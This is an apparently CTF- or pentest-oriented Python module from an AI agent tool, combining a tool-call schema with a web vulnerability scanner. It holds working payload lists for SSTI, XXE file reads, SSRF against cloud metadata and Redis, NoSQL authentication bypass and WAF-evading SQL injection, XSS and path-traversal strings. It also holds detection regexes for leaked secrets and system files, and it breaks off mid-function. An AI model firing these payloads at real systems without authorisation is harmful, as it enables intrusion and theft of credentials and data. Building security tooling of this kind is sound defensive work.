from __future__ import annotations

import re
import json
import time
import struct
import random
import asyncio
import os
import inspect
import hashlib
import base64
import urllib.parse
from dataclasses import dataclass, field
from datetime import datetime, timezone
from typing import Any, Literal
from urllib.parse import urljoin, urlparse
from pathlib import Path

import httpx
from pydantic import BaseModel, Field
import random as _random
import time as _time_module

from ccode.configuration import data_dir, env
from ccode.forensics import analyze_file_header, determine_file_type as _shared_file_type, extract_strings as _shared_extract_strings
from ccode.scope import Scope
from ccode.llm import is_loopback_url


def _err_text(e: BaseException) -> str:
    """Never-empty, informative error text. httpx connection errors often have
    an empty str() and carry the real reason in __cause__ — without this, the UI
    showed bare "ConnectError: " / "Error fetching ...: " with nothing after."""
    detail = str(e).strip() or str(getattr(e, "__cause__", "") or "").strip() or repr(e).strip()
    if not detail or detail == type(e).__name__:
        return type(e).__name__
    return f"{type(e).__name__}: {detail}"


# ---- Shared Runtime Service Registry (Browser, Subagents, Computer Use, Sandbox) ----
# Registered once by web.py so ToolRegistry & CCodeMcpServer can access live
# runtime services without circular imports.
_RUNTIME_SERVICES: dict[str, Any] = {
    "browser": None,
    "subagents": None,
    "computer_use": None,
    "sandbox": None,
    "active_request_var": None,
    "mcp_manager": None,
}


def register_runtime_services(
    *,
    browser: Any = None,
    subagents: Any = None,
    computer_use: Any = None,
    sandbox: Any = None,
    active_request_var: Any = None,
    mcp_manager: Any = None,
) -> None:
    if browser is not None:
        _RUNTIME_SERVICES["browser"] = browser
    if subagents is not None:
        _RUNTIME_SERVICES["subagents"] = subagents
    if computer_use is not None:
        _RUNTIME_SERVICES["computer_use"] = computer_use
    if sandbox is not None:
        _RUNTIME_SERVICES["sandbox"] = sandbox
    if active_request_var is not None:
        _RUNTIME_SERVICES["active_request_var"] = active_request_var
    if mcp_manager is not None:
        _RUNTIME_SERVICES["mcp_manager"] = mcp_manager


def get_runtime_services() -> dict[str, Any]:
    return _RUNTIME_SERVICES



# ---- Flag & Secrets Patterns ----
# Bare 32/40/64 hex strings match ordinary ETags, CSRF tokens, and asset hashes,
# which previously aborted autonomous scans on step 1. Require explicit CTF prefixes.
FLAG_PATTERNS = [
    re.compile(r"(?i)(?:flag|ctf)\{[^}\s]{4,200}\}"),
    re.compile(r"(?i)CTF\{[a-zA-Z0-9!@#$%^&*()_+]{4,200}\}"),
    re.compile(r"(?i)FLAG_[a-zA-Z0-9_]{4,100}"),
    re.compile(r"(?i)hack\{[^}]{4,200}\}"),
    re.compile(r"(?i)root\{[^}]{4,200}\}"),
    re.compile(r"(?i)(?:flag|ctf)\s*[:=]\s*[0-9a-f]{32,64}\b"),
]

SECRET_PATTERNS = [
    (re.compile(r"AKIA[0-9A-Z]{16}"),                            "AWS Access Key"),
    (re.compile(r"(?i)aws.?secret.?[\"']?[=:]\s*['\"][^'\"]{20,}"), "AWS Secret Key"),
    (re.compile(r"(?i)-----BEGIN (RSA|EC|DSA|OPENSSH) PRIVATE KEY-----"), "Private Key"),
    (re.compile(r"(?i)ghp_[0-9a-zA-Z]{36}"),                      "GitHub Token"),
    (re.compile(r"(?i)github.?token[\"']?[=:]\s*['\"][^'\"]{10,}"), "GitHub Token"),
    (re.compile(r"(?i)eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"), "JWT Token"),
    (re.compile(r"(?i)sk_live_[0-9a-zA-Z]{24,}"),                  "Stripe Live Key"),
    (re.compile(r"(?i)xox[baprs]-[0-9a-zA-Z-]{10,}"),             "Slack Token"),
    (re.compile(r"(?i)api.?key[\"']?[=:]\s*['\"][^'\"]{10,}"),   "API Key"),
    (re.compile(r"(?i)password[\"']?[=:]\s*['\"][^'\"]{4,}"),    "Password"),
    (re.compile(r"(?i)connection.?string[\"']?[=:]\s*['\"][^'\"]{10,}"), "Connection String"),
    (re.compile(r"(?i)AIza[0-9A-Za-z_-]{35}"),                    "Google API Key"),
    (re.compile(r"(?i)sk-[0-9a-zA-Z]{48}"),                        "OpenAI API Key"),
]

# ---- SSTI Payloads ----
SSTI_PAYLOADS = [
    ("{{7*7}}",         "Jinja2/Twig"),
    ("${7*7}",          "FreeMarker/MVEL"),
    ("<%= 7*7 %>",      "ERB/eRuby"),
    ("#{7*7}",          "Pug/Jade"),
    ("{{'X' * 100}}",   "Jinja2 overflow"),
    ("{{config}}",      "Jinja2 config leak"),
    ("{{self.__init__.__globals__}}", "Jinja2 globals"),
]

# ---- XXE Payloads ----
XXE_PAYLOADS = [
    """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>""",
    """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>""",
    """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://detect.example.com/xxe"> %xxe;]><root>test</root>""",
]

# ---- SSRF Payloads ----
SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1:80",
    "http://localhost:22",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:6379/info",
]

# ---- NoSQL Payloads ----
NOSQL_PAYLOADS = [
    {'username': {'$ne': ''}, 'password': {'$ne': ''}},
    {'$where': '1'},
    {'username': {'$regex': '.*'}},
    {'username': {'$gt': ''}},
    {'$or': [{}, {}]},
]

# ---- Technology Fingerprints ----
def response_headers(response: httpx.Response) -> httpx.Headers:
    """Return response headers as a case-insensitive mapping.

    httpx normalizes header names to lowercase ('server', 'set-cookie'). Wrapping
    them in ``dict(...)`` produces case-sensitive keys, so every downstream
    ``headers.get("Server")`` silently returns ``None`` — which is how the
    Server banner, Set-Cookie and X-Powered-By checks used to come up empty.
    Keep the httpx Headers object so lookups stay case-insensitive and repeated
    headers remain reachable via ``get_list()``.
    """
    return response.headers


TECH_FINGERPRINTS = {
    "X-Powered-By": {
        "PHP": [r"PHP/[\d.]+"],
        "ASP.NET": [r"ASP\.NET"],
        "Express": [r"Express"],
    },
    "Server": {
        "Apache": [r"Apache/?[\d.]*"],
        "Nginx": [r"nginx/?[\d.]*"],
        "IIS": [r"Microsoft-IIS/[\d.]+"],
        "Tomcat": [r"Apache-Coyote"],
        "Caddy": [r"Caddy"],
    },
    "Set-Cookie": {
        "Laravel": [r"laravel_session"],
        "Django": [r"sessionid"],
        "Rails": [r"_session_id"],
        "JSESSIONID": [r"JSESSIONID"],
        "PHPSESSID": [r"PHPSESSID"],
        "ASP.NET": [r"ASP\.NET_SessionId"],
    },
}

TECH_FINGERPRINTS_COMPILED: dict[str, dict[str, list[re.Pattern[str]]]] = {
    hdr: {tech: [re.compile(p, re.IGNORECASE) for p in pats] for tech, pats in techs.items()}
    for hdr, techs in TECH_FINGERPRINTS.items()
}

WAF_SIGNATURES_COMPILED: dict[str, list[tuple[re.Pattern[str], str]]] = {
    "Cloudflare": [(re.compile(r"cf-ray", re.IGNORECASE), "header"), (re.compile(r"__cfduid", re.IGNORECASE), "cookie")],
    "AWS WAF": [(re.compile(r"X-Amzn-RequestId", re.IGNORECASE), "header"), (re.compile(r"aws", re.IGNORECASE), "header")],
    "ModSecurity": [(re.compile(r"mod_security", re.IGNORECASE), "body")],
    "Imperva": [(re.compile(r"X-CDN", re.IGNORECASE), "header"), (re.compile(r"incap_ses", re.IGNORECASE), "cookie")],
    "F5 BIG-IP": [(re.compile(r"BIGipServer", re.IGNORECASE), "cookie"), (re.compile(r"TS[0-9a-f]{6}", re.IGNORECASE), "cookie")],
    "Fortinet": [(re.compile(r"FORTIWAFSID", re.IGNORECASE), "cookie"), (re.compile(r"X-Fortinet", re.IGNORECASE), "header")],
}

LFI_CRITICAL_RULES: list[tuple[re.Pattern[str], str, str]] = [
    (re.compile(r"root:\$[0-9a-z\$/\.=]+:"), "critical", "/etc/shadow"),
    (re.compile(r"-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----"), "critical", "private key"),
    (re.compile(r"ssh-rsa AAAA[0-9A-Za-z+/=]{20,}"), "critical", "SSH public key"),
    (re.compile(r"(?i)\b(?:DB_PASSWORD|DATABASE_URL|APP_KEY|AWS_SECRET_ACCESS_KEY)\s*="), "critical", "credentials in config"),
    (re.compile(r"(?i)\bPATH=[^\s]*:/(?:usr|bin)"), "critical", "/proc/self/environ"),
    (re.compile(r"\[core\]\s*\n\s*repositoryformatversion"), "high", ".git/config"),
]

LFI_HIGH_RULES: list[tuple[re.Pattern[str], str, str]] = [
    (re.compile(r"root:x:0:0:[^:]*:/root:"), "high", "/etc/passwd"),
    (re.compile(r"daemon:x:\d+:\d+:"), "high", "unix user database"),
    (re.compile(r"<\?php"), "high", "PHP source code"),
    (re.compile(r"<\?="), "high", "PHP short-echo source"),
    (re.compile(r"(?i)define\s*\(\s*['\"]DB_NAME"), "high", "PHP config source"),
    (re.compile(r"#!\s*/bin/(?:ba)?sh"), "high", "shell script"),
    (re.compile(r"\[fonts\]"), "high", "windows win.ini"),
    (re.compile(r"# This is a sample HOSTS file|127\.0\.0\.1\s+localhost"), "medium", "hosts file"),
    (re.compile(r"(?i)BEGIN (?:RSA|OPENSSH)"), "critical", "private key"),
]

LFI_B64_RE = re.compile(r"[A-Za-z0-9+/]{120,}={0,2}")
SCRIPT_SRC_JS_RE = re.compile(r"""<script[^>]+src=["']([^"']+\.js)["']""", re.IGNORECASE)
SCRIPT_SRC_ANY_RE = re.compile(r"""<script[^>]+src=["']([^"']+)["']""", re.IGNORECASE)
INLINE_SCRIPT_RE = re.compile(r"<script[^>]*>(.*?)</script>", re.IGNORECASE | re.DOTALL)

HTML_FINGERPRINTS = {
    "WordPress": [(re.compile(r"wp-content"), "WordPress CMS")],
    "jQuery": [(re.compile(r"jquery[.\d]*\.js"), "jQuery")],
    "Bootstrap": [(re.compile(r"bootstrap[.\d]*\.css"), "Bootstrap")],
    "React": [(re.compile(r"react[.\d]*\.js"), "React")],
    "Vue": [(re.compile(r"vue[.\d]*\.js"), "Vue.js")],
    "Angular": [(re.compile(r"ng-version"), "Angular")],
    "Drupal": [(re.compile(r"Drupal\.settings"), "Drupal")],
    "Joomla": [(re.compile(r"Joomla![\d.]+"), "Joomla")],
    "Jenkins": [(re.compile(r"Jenkins[\d.]+"), "Jenkins")],
    "Swagger": [(re.compile(r"swagger[-\w]*\.js"), "Swagger UI")],
    "GraphQL": [(re.compile(r"graphql"), "GraphQL")],
}

JS_PATTERNS = {
    "api_endpoint": re.compile(r"""["'](?:/api/[^"'\s]{2,60})["']"""),
    "internal_host": re.compile(r"""["'](?:https?://(?:10\.\d{1,3}|172\.1[6-9]|172\.2\d|172\.3[01]|192\.168)\.\d{1,3}\.\d{1,3}[^"'\s]{0,80})["']"""),
    "jwt_token": re.compile(r"""eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"""),
    "aws_s3": re.compile(r"""["'](?:https?://[^"'\s]+\.s3\.amazonaws\.com[^"'\s]{0,80})["']"""),
    "git_repo": re.compile(r"""["'](?:https?://[^"'\s]*github\.com[^"'\s]{0,80})["']"""),
}

# ---- Rate Limiting & UA Pool ----
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/537.36 Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
]


class Action(BaseModel):
    # str (not a Literal enum) so MCP tools — mcp__<server>__<tool> — can be
    # validated and dispatched; unknown names fall back to the MCP manager
    # and finally to an explicit unavailable-tool error in ToolRegistry.execute.
    tool: str = Field(min_length=1, max_length=120)
    reason: str = Field(min_length=1, max_length=500)
    path: str | None = None
    log_id: str | None = None
    offset: int = Field(default=0, ge=0)
    start_line: int | None = Field(default=None, ge=1)
    end_line: int | None = Field(default=None, ge=1)
    edits: list[dict[str, str]] | None = Field(default=None, min_length=1, max_length=100)
    content: str | None = None
    expected_sha256: str | None = None
    method: Literal["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"] = "GET"
    data: dict[str, str] | None = None
    json_data: Any = None
    headers: dict[str, str] | list[str] | None = None
    params: dict[str, str] | None = None
    message: str | None = None
    wordlist: list[str] | None = None
    test_payload: str | None = None
    file_id: str | None = None
    query: str | None = None
    search_query: str | None = None
    ports: list[int] | None = None
    param_name: str | None = None
    command: str | None = None
    timeout: int | None = None
    job_id: str | None = None
    signal: str | None = None
    approved: bool = False
    severity: Literal["critical", "high", "medium", "low", "info"] = "info"
    vuln_title: str | None = None
    action: str | None = None
    hwnd: int | None = None
    pid: int | None = None
    keys: str | None = None
    x: float | None = None
    y: float | None = None
    width: int | None = None
    height: int | None = None
    reveal: bool = False
    app: str | None = None
    title: str | None = None
    # Office Suite (Word / Excel / PPT / PDF) arguments
    subtitle: str | None = None
    header: str | None = None
    footer: str | None = None
    also_pdf: bool = False
    output_path: str | None = None
    source_docx: str | None = None
    input_paths: list[str] | None = None
    operation: str | None = None
    operations: list[dict[str, Any]] | None = None
    sections: list[dict[str, Any]] | None = None
    sheets: list[dict[str, Any]] | None = None
    slides: list[dict[str, Any]] | None = None
    rows: list[list[Any]] | None = None
    pages: str | list[int] | None = None
    text: str | None = None
    new_text: str | None = None
    angle: int | None = None
    font_size: float | None = None
    color: str | None = None
    page: int | None = None
    sheet: str | None = None
    theme: str | None = None
    html: str | None = None
    page_size: str | None = None
    append_to_existing: bool = False
    metadata: dict[str, str] | None = None
    paths: list[str] | None = None
    mode: str | None = None
    focus: str | None = None
    max_chars_per_doc: int | None = None
    expected_rows: dict[str, int] | None = None
    overwrite: bool = False
    dry_run: bool = False
    ranges: list[str] | None = None
    chunk_size: int | None = None
    lang: str | None = None
    output_format: str | None = None
    encoding: str | None = None
    line_ending: str | None = None
    delimiter: str | None = None
    format: str | None = None
    # Background terminal, Subagents & Built-in Browser arguments
    daemon: bool = False
    subagent_type: str | None = None
    subagent_id: str | None = None
    role: str | None = None
    model: str | None = None
    prompt: str | None = None
    workspace: str | None = None
    wait: bool = True
    url: str | None = None
    ref: int | None = None
    selector: str | None = None
    clear: bool = False
    submit: bool = False
    direction: str | None = None
    amount: int | None = None
    label: str | None = None


@dataclass
class ToolResult:
    ok: bool
    output: str
    metadata: dict[str, Any] = field(default_factory=dict)


# A selected project exposes a small, predictable tool vocabulary. Keep the
# schema and runtime validation in one place; a hidden tool is also unavailable.
PROJECT_TOOL_ARGS = {
    'tool_output_read': ({'log_id', 'offset'}, {'log_id'}),
    'project_file_search': ({'query', 'path'}, {'query'}),
    'project_file_outline': ({'path'}, {'path'}),
    'project_file_read': ({'path', 'offset', 'start_line', 'end_line'}, {'path'}),
    'project_file_patch': ({'path', 'edits', 'expected_sha256'}, {'path', 'edits', 'expected_sha256'}),
    'project_file_write': ({'path', 'content', 'expected_sha256'}, {'path', 'content'}),
    'host_folder_read': ({'path', 'offset'}, {'path'}),
    'terminal_run': ({'command', 'timeout'}, {'command'}),
    'terminal_start': ({'command', 'daemon'}, {'command'}),
    'terminal_logs': ({'job_id', 'timeout'}, {'job_id'}),
    'terminal_stop': ({'job_id', 'signal'}, {'job_id'}),
    'terminal_list': (set(), set()),
    'terminal_tools': (set(), set()),
    'host_info': (set(), set()),
    'mac_system_info': (set(), set()),
    'win_system_info': (set(), set()),
    'office_word_create': ({'path', 'title', 'subtitle', 'content', 'sections', 'header', 'footer', 'also_pdf', 'overwrite'}, {'path'}),
    'office_word_edit': ({'path', 'output_path', 'operations', 'overwrite', 'dry_run'}, {'path', 'operations'}),
    'office_excel_create': ({'path', 'title', 'headers', 'rows', 'sheets', 'append_to_existing', 'overwrite', 'expected_rows'}, {'path'}),
    'office_excel_analyze': ({'path', 'sheet', 'expected_rows'}, {'path'}),
    'office_excel_edit': ({'path', 'output_path', 'operations', 'overwrite', 'dry_run', 'expected_rows'}, {'path', 'operations'}),
    'office_ppt_create': ({'path', 'title', 'subtitle', 'slides', 'theme', 'overwrite'}, {'path', 'slides'}),
    'office_ppt_edit': ({'path', 'output_path', 'operations', 'overwrite', 'dry_run'}, {'path', 'operations'}),
    'office_pdf_create': ({'path', 'title', 'subtitle', 'content', 'html', 'sections', 'source_docx', 'page_size', 'overwrite'}, {'path'}),
    'office_pdf_edit': ({'path', 'operation', 'output_path', 'input_paths', 'pages', 'ranges', 'chunk_size', 'text', 'new_text', 'angle', 'x', 'y', 'font_size', 'color', 'page', 'metadata', 'overwrite', 'dry_run'}, {'operation'}),
    'office_read': ({'path', 'page', 'sheet'}, {'path'}),
    'office_batch_compare': ({'paths', 'mode', 'focus', 'max_chars_per_doc'}, {'paths'}),
    'office_batch_ocr': ({'paths', 'pages', 'lang', 'output_format', 'output_path', 'overwrite'}, {'paths'}),
    'office_text_export': ({'path', 'content', 'output_path', 'encoding', 'line_ending', 'delimiter', 'overwrite', 'dry_run'}, set()),
    'office_image_edit': ({'path', 'output_path', 'output_format', 'operations', 'overwrite', 'dry_run'}, {'operations'}),
    'office_preview_diff': ({'path', 'format', 'operation', 'operations', 'output_path', 'overwrite', 'input_paths', 'pages', 'ranges', 'chunk_size', 'text', 'new_text', 'angle', 'page', 'metadata', 'content', 'encoding', 'line_ending', 'delimiter', 'output_format'}, set()),
    # Subagents (isolated child agents)
    'invoke_subagent': ({'subagent_type', 'role', 'prompt', 'workspace', 'wait', 'timeout'}, {'subagent_type', 'prompt'}),
    'subagent_status': ({'subagent_id'}, set()),
    'send_subagent_message': ({'subagent_id', 'message', 'wait'}, {'subagent_id', 'message'}),
    'kill_subagent': ({'subagent_id'}, {'subagent_id'}),
    # Built-in Interactive Browser & Desktop tools (Unified Tool Loop)
    'browser_open': ({'url'}, {'url'}),
    'browser_snapshot': (set(), set()),
    'browser_click': ({'ref', 'selector', 'x', 'y', 'label'}, set()),
    'browser_type': ({'text', 'ref', 'selector', 'clear', 'submit', 'label'}, {'text'}),
    'browser_scroll': ({'direction', 'amount'}, set()),
    'browser_screenshot': (set(), set()),
    'browser_delegate': ({'prompt', 'url'}, {'prompt'}),
    'computer_use_task': ({'prompt'}, {'prompt'}),
    'note': ({'message'}, set()),
    'finish': ({'message'}, set()),
}


def validate_project_action(data: dict) -> Action:
    data = dict(data)
    if data.get('tool') == 'open_folder':
        data['tool'] = 'host_folder_read'
    name = data.get('tool')
    if not isinstance(name, str) or name not in PROJECT_TOOL_ARGS:
        raise ValueError(f'项目模式不提供工具：{name}')
    allowed, required = PROJECT_TOOL_ARGS[name]
    extra = set(data) - allowed - {'tool', 'reason'}
    if extra:
        raise ValueError('不支持的参数：' + ', '.join(sorted(extra)))
    missing = (required | {'reason'}) - set(data)
    if missing:
        raise ValueError('缺少参数：' + ', '.join(sorted(missing)))
    for key in ('reason', 'path', 'command', 'job_id', 'url', 'prompt', 'subagent_type', 'subagent_id'):
        if key in data and data[key] is not None and (not isinstance(data[key], str) or not data[key].strip()):
            raise ValueError(f'{key} 必须是非空字符串')
    for coord in ('x', 'y'):
        if coord in data and isinstance(data[coord], int) and not isinstance(data[coord], bool):
            data[coord] = float(data[coord])
    if 'content' in data and not isinstance(data['content'], str):
        raise ValueError('content 必须是字符串')
    sha = data.get('expected_sha256')
    if sha not in (None, '') and (not isinstance(sha, str) or not re.fullmatch(r'[0-9a-f]{64}', sha)):
        raise ValueError('expected_sha256 必须是 project_file_read 返回的 64 位哈希')
    action = Action.model_validate(data, strict=True)
    if action.timeout is not None and not 1 <= action.timeout <= 900:
        raise ValueError('timeout 必须在 1–900 秒之间')
    if action.signal is not None and action.signal not in {'TERM', 'KILL', 'INT'}:
        raise ValueError('signal 必须是 TERM、KILL 或 INT')
    if action.direction is not None and action.direction not in {'down', 'up'}:
        raise ValueError('direction 必须是 down 或 up')
    if action.workspace is not None and action.workspace not in {'inherit', 'worktree'}:
        raise ValueError('workspace 必须是 inherit 或 worktree')
    return action


def project_tool_schemas(descriptions: list[dict]) -> list[dict]:
    from ccode.chat_support import _tool_schemas
    schemas = _tool_schemas(descriptions)
    for schema in schemas:
        fn = schema['function']
        if fn['name'] not in PROJECT_TOOL_ARGS:
            continue
        allowed, required = PROJECT_TOOL_ARGS[fn['name']]
        params = fn['parameters']
        params['required'] = ['reason', *sorted(required)]
        params['additionalProperties'] = False
        if 'edits' in allowed:
            params['properties']['edits'] = {'type': 'array', 'minItems': 1, 'maxItems': 100,
                'items': {'type': 'object', 'properties': {'old_text': {'type': 'string', 'minLength': 1},
                 'new_text': {'type': 'string'}}, 'required': ['old_text', 'new_text'], 'additionalProperties': False}}
        if 'offset' in allowed:
            params['properties']['offset'] = {'type': 'integer', 'minimum': 0}
        if 'timeout' in allowed:
            params['properties']['timeout'] = {'type': 'integer', 'minimum': 1, 'maximum': 900}
        if 'ref' in allowed:
            params['properties']['ref'] = {'type': 'integer', 'minimum': 1, 'maximum': 500}
        if 'amount' in allowed:
            params['properties']['amount'] = {'type': 'integer', 'minimum': 80, 'maximum': 2000}
        if 'subagent_type' in allowed:
            params['properties']['subagent_type'] = {'type': 'string', 'enum': ['research', 'browser', 'coder', 'reviewer']}
        if 'workspace' in allowed:
            params['properties']['workspace'] = {'type': 'string', 'enum': ['inherit', 'worktree']}
        if 'direction' in allowed:
            params['properties']['direction'] = {'type': 'string', 'enum': ['down', 'up']}
    return schemas


@dataclass
class Vulnerability:
    title: str
    severity: Literal["critical", "high", "medium", "low", "info"]
    description: str
    endpoint: str
    evidence: str = ""
    recommendation: str = ""

    def __post_init__(self):
        self.id = hashlib.md5(
            f"{self.title}{self.endpoint}".encode()
        ).hexdigest()[:8]



# ---- WAF Bypass Encodings ----
WAF_BYPASS_ENCODINGS: dict[str, list[str]] = {
    "sql": [
        ("URL double encode", "%2527%2520OR%25201%253D1"),
        ("Unicode normalize", "\u0027 OR 1=1--"),
        ("Case variation", "SeLeCt * FrOm users"),
        ("Whitespace bypass", "'/**/OR/**/1=1--"),
        ("Null byte", "' OR 1=1--%00"),
        ("Comment injection", "'/**/OR/**/1=1/**/--"),
        ("Hex encoding", "' OR 0x31=0x31--"),
    ],
    "xss": [
        ("HTML entity", "&lt;script&gt;alert(1)&lt;/script&gt;"),
        ("Case mix", "<ScRiPt>alert(1)</sCrIpT>"),
        ("Null byte", "<script%00>alert(1)</script>"),
        ("Event handler obfuscation", "<img src=x onerror=\"alert(1)\">"),
        ("SVG obfuscation", "<svg/onload=alert(1)>"),
    ],
    "path_traversal": [
        ("Double encoding", "..%252f..%252f..%252fetc/passwd"),
        ("Unicode dots", "..%c0%ae..%c0%ae/etc/passwd"),
        ("Backslash variant", "..\\..\\..\\windows/win.ini"),
    ],
}

ENCODING_VARIANTS: dict[str, dict[str, str]] = {
    "url_single": {"'": "%27", " ": "%20", "=": "%3D", "--": "%2D%2D"},
    "url_double": {"%": "%25"},
    "unicode": {"'": "\u0027", "\"": "\u0022"},
}


# ---- Response Differential Analysis ----

@dataclass
class BaselineResponse:
    status: int
    length: int
    time_ms: float
    body_hash: str
    snippet: str      # first 500 chars


class DiffEngine:
    """Compare injection responses against baseline to detect anomalies."""

    def __init__(self):
        self.baselines: dict[str, BaselineResponse] = {}

    async def take_baseline(self, key: str, client: Any, url: str, method: str = "GET",
                            data: Any = None, headers: dict | None = None,
                            params: Any = None) -> BaselineResponse:
        """Capture a baseline response for later comparison."""
        import time
        start = time.monotonic()
        try:
            if method.upper() == "POST":
                resp = await client.post(url, data=data or {}, headers=headers or {}, params=params, timeout=15)
            else:
                resp = await client.get(url, headers=headers or {}, params=params, timeout=15)
            elapsed = (time.monotonic() - start) * 1000
            body = resp.text[:5000]
            bl = BaselineResponse(
                status=resp.status_code,
                length=len(resp.text),
                time_ms=elapsed,
                body_hash=hashlib.md5(body.encode()).hexdigest(),
                snippet=body[:500],
            )
            self.baselines[key] = bl
            return bl
        except Exception:
            bl = BaselineResponse(status=0, length=0, time_ms=0, body_hash="", snippet="")
            self.baselines[key] = bl
            return bl

    def compare(self, key: str, status: int, length: int, time_ms: float, body: str) -> list[str]:
        """Compare a response against baseline. Returns list of anomaly descriptions."""
        baseline = self.baselines.get(key)
        if baseline is None or baseline.status == 0:
            return ["no baseline available"]
        anomalies: list[str] = []
        # Status change
        if status != baseline.status:
            anomalies.append(f"status: {baseline.status} -> {status}")
        # Length change (>20%)
        if baseline.length > 0:
            ratio = abs(length - baseline.length) / baseline.length
            if ratio > 0.2:
                direction = "larger" if length > baseline.length else "smaller"
                anomalies.append(f"length: {baseline.length} -> {length} ({ratio*100:.0f}% {direction})")
        # Time anomaly (>3x slower)
        if baseline.time_ms > 0 and time_ms > baseline.time_ms * 3:
            anomalies.append(f"time: {baseline.time_ms:.0f}ms -> {time_ms:.0f}ms (3x+ slower)")
        # Content hash change
        body_hash = hashlib.md5(body[:5000].encode()).hexdigest()
        if body_hash != baseline.body_hash and len(anomalies) == 0:
            anomalies.append("content changed")
        return anomalies


# ---- HTML Form Parser ----

@dataclass
class DiscoveredParam:
    name: str
    source: str        # form, url, json, header
    method: str        # GET, POST
    endpoint: str
    input_type: str = "text"  # text, password, hidden, file, select, textarea, json_field


def parse_html_params(html: str, base_url: str) -> list[DiscoveredParam]:
    """Parse HTML to discover forms and their parameters."""
    params: list[DiscoveredParam] = []
    # Find forms
    form_pattern = re.compile(
        r'<form[^>]*?action=[\'"]?([^\'"\s>]+)[\'"]?[^>]*?method=[\'"]?([a-zA-Z]+)[\'"]?[^>]*?>',
        re.IGNORECASE | re.DOTALL
    )
    for form_match in form_pattern.finditer(html):
        action = form_match.group(1)
        method = form_match.group(2).upper() or "GET"
        endpoint = urljoin(base_url, action)
        # Find all inputs in this form
        form_end = html.find("</form>", form_match.end())
        form_content = html[form_match.start():form_end if form_end > 0 else len(html)]
        input_pattern = re.compile(
            r'<(input|select|textarea)[^>]*?name=[\'"]?([^\'"\s>]+)[\'"]?[^>]*?(?:type=[\'"]?([a-zA-Z-]+)[\'"]?)?',
            re.IGNORECASE
        )
        for inp_match in input_pattern.finditer(form_content):
            tag = inp_match.group(1).lower()
            name = inp_match.group(2)
            itype = inp_match.group(3) or ("textarea" if tag == "textarea" else "select" if tag == "select" else "text")
            if name:
                params.append(DiscoveredParam(
                    name=name, source="form", method=method,
                    endpoint=endpoint, input_type=itype
                ))
    # Find URL parameters in links
    link_pattern = re.compile(r'<a[^>]*?href=[\'"]?([^\'"\s>]+)[\'"]?', re.IGNORECASE)
    for link_match in link_pattern.finditer(html):
        href = link_match.group(1)
        if "?" in href:
            qs = href.split("?")[1]
            for pair in qs.split("&"):
                if "=" in pair:
                    name = pair.split("=")[0]
                    params.append(DiscoveredParam(
                        name=name, source="url", method="GET",
                        endpoint=urljoin(base_url, href.split("?")[0])
                    ))
    return params


def parse_json_params(body: str) -> list[DiscoveredParam]:
    """Try to discover JSON API parameter patterns from JavaScript."""
    params: list[DiscoveredParam] = []
    # Look for fetch/axios like: { method: 'POST', body: JSON.stringify({ key: value }) }
    json_obj_pattern = re.compile(r'JSON\.stringify\(\s*\{([^}]+)\}')
    for match in json_obj_pattern.finditer(body):
        inner = match.group(1)
        for key_match in re.finditer(r'(\w+)\s*:', inner):
            params.append(DiscoveredParam(
                name=key_match.group(1), source="json", method="POST",
                endpoint="", input_type="json_field"
            ))
    # Also look for common API patterns: data: { key: value }
    data_pattern = re.compile(r'data\s*:\s*\{([^}]+)\}')
    for match in data_pattern.finditer(body):
        inner = match.group(1)
        for key_match in re.finditer(r'(\w+)\s*:', inner):
            params.append(DiscoveredParam(
                name=key_match.group(1), source="json", method="POST",
                endpoint="", input_type="json_field"
            ))
    return params


# ---- Reflection Context Analysis (reflected XSS) ----

def html_escape(value: str, quote: bool = True) -> str:
    """Escape markup the way a correct server-side output encoder would.

    Used to tell "payload was escaped" apart from "payload reached the DOM raw".
    """
    out = value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    if quote:
        out = out.replace('"', "&quot;").replace("'", "&#x27;")
    return out


def _enclosing_quote(segment: str) -> str:
    """Guess the quote character that opened the value ending at `segment`."""
    anchors = "=(,[:"
    cut = -1
    for ch in anchors:
        pos = segment.rfind(ch)
        if pos > cut:
            cut = pos
    rest = segment[cut + 1:].lstrip() if cut != -1 else segment.lstrip()
    if rest.startswith('"'):
        return '"'
    if rest.startswith("'"):
        return "'"
    return ""


def _find_reflection_contexts(body: str, marker: str) -> list[dict[str, Any]]:
    """Locate every occurrence of `marker` in `body` and classify its context.

    Returned contexts: html_text, tag_attribute, url_attribute, js_string,
    js_code, css, html_comment. Each entry also carries the quote char that
    encloses the value (attribute / JS string) so we can pick a breakout
    payload that actually matches the sink.
    """
    contexts: list[dict[str, Any]] = []
    for match in re.finditer(re.escape(marker), body):
        idx = match.start()
        prefix = body[:idx]
        script_open, script_close = prefix.rfind("<script"), prefix.rfind("</script")
        style_open, style_close = prefix.rfind("<style"), prefix.rfind("</style")
        comment_open, comment_close = prefix.rfind("<!--"), prefix.rfind("-->")
        tag_open, tag_close = prefix.rfind("<"), prefix.rfind(">")

        in_script = script_open != -1 and script_open > script_close
        in_style = style_open != -1 and style_open > style_close
        in_comment = comment_open != -1 and comment_open > comment_close
        in_tag = tag_open > tag_close

